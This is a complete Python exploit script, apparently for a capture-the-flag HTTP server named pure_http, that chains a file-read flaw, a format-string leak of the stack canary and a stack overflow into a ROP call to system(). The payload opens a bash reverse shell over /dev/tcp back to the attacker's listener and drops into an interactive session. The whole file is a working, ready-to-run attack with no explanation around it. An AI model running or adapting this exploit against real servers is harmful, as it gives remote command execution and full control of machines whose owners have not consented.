#!/usr/bin/env python3
"""Remote RCE for pure_http (worker01.flag4jobs.live).

Chain: LFI maps -> libc base; fmt %14$p -> canary; %29$p -> rbp_ss;
body-param OOB -> timestamp = S; strcpy smashes up to canary;
remove_newline writes the canary's NUL LSB back; saved RBP pivots
parse_request's epilogue into the request buffer -> ROP -> system,
which launches an interactive reverse shell back to this host.

Usage: remote_rce.py [host] [port] [lhost] [lport]
       remote_rce.py [host] [port] [lport]
       lhost/lport also come from LHOST / LPORT; lhost auto-detects.
"""
import argparse
import os
import re
import sys
import tempfile

from pwn import ELF, ROP, context, listen, p64, remote
from pwnlib.util.net import interfaces4

K_OFFSET    = 0x2040
POS_CANARY  = 14
POS_RBP_SS  = 29
REV_TIMEOUT = 60

context.log_level = os.environ.get('LOG_LEVEL', 'warning')


def default_lhost():
    """Return the first non-loopback IPv4 address, if one exists."""
    for iface, addrs in interfaces4().items():
        if iface in (b'lo', 'lo'):
            continue
        for addr in addrs:
            if not addr.startswith('127.'):
                return addr
    return '127.0.0.1'


def parse_cli():
    parser = argparse.ArgumentParser(description='PureHTTP remote RCE -> interactive reverse shell')
    parser.add_argument('host', type=str)
    parser.add_argument('port',  type=int)
    parser.add_argument('arg3', nargs='?', help='lhost, or lport if numeric')
    parser.add_argument('arg4', nargs='?', type=int, help='lport when lhost is arg3')
    parser.add_argument('--lhost', default=os.environ.get('LHOST'))
    parser.add_argument('--lport', type=int, default=None)
    ns = parser.parse_args()

    lhost = ns.lhost
    lport = ns.lport if ns.lport is not None else int(os.environ.get('LPORT', 4444))

    if ns.arg3 is not None:
        if ns.arg3.isdigit() and ns.arg4 is None:
            lport = int(ns.arg3)
        else:
            lhost = ns.arg3
            if ns.arg4 is not None:
                lport = ns.arg4

    if lhost is None:
        lhost = default_lhost()
    return ns.host, ns.port, lhost, lport


HOST, PORT, LHOST, LPORT = parse_cli()


def conn_send(raw, timeout=5):
    io = remote(HOST, PORT, timeout=timeout)
    try:
        io.send(raw)
        return io.recvall(timeout=timeout)
    finally:
        io.close()


def http_get(path):
    if isinstance(path, str):
        path = path.encode()
    return conn_send(b'GET ' + path + b' HTTP/1.1\r\nHost: x\r\n\r\n')


def contact(email):
    body = b'email=' + email
    raw = (b'POST /contact-us HTTP/1.1\r\nHost: x\r\nContent-Length: ' + str(len(body)).encode() +
           b'\r\nConnection: close\r\n\r\n' + body)
    return conn_send(raw)


def lfi(path):
    if isinstance(path, str):
        path = path.encode()
    data = http_get(b'/assets/' + path)
    _, _, body = data.partition(b'\r\n\r\n')
    return body


def libc_offsets(libc_bytes):
    fd, path = tempfile.mkstemp(prefix='rlibc_')
    try:
        with os.fdopen(fd, 'wb') as f:
            f.write(libc_bytes)
        elf = ELF(path, checksec=False)
        rop = ROP(elf)
        pop_rdi = rop.find_gadget(['pop rdi', 'ret'])
        offs = {
            'system': elf.sym['system'],
            'exit': elf.sym['exit'],
        }
        if pop_rdi is not None:
            offs['pop_rdi'] = pop_rdi.address
        return offs
    finally:
        os.unlink(path)


# 1. libc base + deployed libc path from maps
maps = lfi('/proc/self/maps').decode(errors='replace')
libc_base, libc_path = None, None
for line in maps.splitlines():
    if 'libc.so.6' in line:
        parts = line.split()
        libc_base = int(parts[0].split('-')[0], 16)
        libc_path = parts[-1]
        break
assert libc_base, maps[:400]
print('[+] libc base = %#x (%s)' % (libc_base, libc_path))

# 2. offsets from the deployed libc itself
libc_bytes = lfi(libc_path)
assert libc_bytes[:4] == b'\x7fELF', libc_bytes[:16]
offs = libc_offsets(libc_bytes)
print('[+] libc offsets:', {k: hex(v) for k, v in offs.items()})
assert {'system', 'exit', 'pop_rdi'} <= offs.keys(), offs

# 3. canary + rbp_ss via format string -> log -> LFI
contact(('%%%d$p\n' % POS_CANARY).encode())
contact(('%%%d$p\n' % POS_RBP_SS).encode())
log = lfi('logs/contacts.log').decode(errors='replace')
vals = re.findall(r"We will contact you at '(0x[0-9a-f]+)", log)
assert len(vals) >= 2, repr(log[-300:])
canary = int(vals[-2], 16)
rbp_ss = int(vals[-1], 16)
cb = p64(canary)
recvbuf = rbp_ss - K_OFFSET
print('[+] canary = %#x  rbp_ss = %#x' % (canary, rbp_ss))
print('[+] canary bytes = %s  recvbuf = %#x' % (cb.hex(), recvbuf))

bad = {0x00, 0x0a, 0x26, 0x3d}
if any(b in bad for b in cb[1:]):
    print('[-] canary has a NUL/LF/&/= byte - this instance cannot be exploited; needs a restart')
    sys.exit(1)

# 4. build exploit request
rev_cmd = "bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'" % (LHOST, LPORT)
cmd = rev_cmd.encode() + b'\x00'
print('[+] reverse shell: %s' % rev_cmd)

head = b'POST /contact-us HTTP/1.1\r\nHost: x\r\n\r\n'
params = [('a%d=%d' % (i, i)).encode() for i in range(32)]
body_prefix = b'&'.join(params) + b'&'

CHAIN_LEN = 4 * 8
S_LEN = 24 + 1 + 7 + 6
body_end = len(head) + len(body_prefix) + S_LEN + 1

k = None
for cand in range(max(body_end + 0x40, 0x100), 0x1000):
    if cand % 16 != 8:
        continue
    rb = p64(recvbuf + cand)[:6]
    if any(b in bad or b in (0x09, 0x0b, 0x0c, 0x0d, 0x20) for b in rb):
        continue
    if cand + 8 + CHAIN_LEN + 8 + len(cmd) > 8192:
        continue
    k = cand
    break
assert k, 'no usable k'

cmd_off = k + 8 + CHAIN_LEN + 8
rbp2 = recvbuf + k
rb = p64(rbp2)[:6]
print('[+] k = %#x  rbp2 = %#x  cmd_off = %#x' % (k, rbp2, cmd_off))

S = b'A' * 24 + b'\n' + cb[1:] + rb
req = bytearray(head + body_prefix + S + b'\x00')
req += b'F' * (8192 - len(req))
req[k-8:k] = cb
req[k:k+8] = b'D' * 8
chain = (p64(libc_base + offs['pop_rdi']) +
         p64(recvbuf + cmd_off) +
         p64(libc_base + offs['system']) +
         p64(libc_base + offs['exit']))
req[k+8:k+8+len(chain)] = chain
req[cmd_off:cmd_off+len(cmd)] = cmd
assert len(req) == 8192

# 5. start the listener, fire the exploit, and catch the reverse shell
print('[+] listening on 0.0.0.0:%d for reverse shell (advertising %s)' % (LPORT, LHOST))
shell = listen(LPORT, bindaddr='0.0.0.0', fam='ipv4', timeout=REV_TIMEOUT)

print('[+] firing exploit at %s:%d ...' % (HOST, PORT))
wire = remote(HOST, PORT, timeout=5)
wire.send(bytes(req))

print('[+] waiting up to %ds for reverse shell ...' % REV_TIMEOUT)
if shell.sock is None:
    print('[-] timed out waiting for reverse shell; check that %s:%d is reachable from the target' % (LHOST, LPORT))
    wire.close()
    sys.exit(1)

print('[+] reverse shell connected; dropping to interactive mode (Ctrl-D to exit)')
wire.close()
shell.interactive()
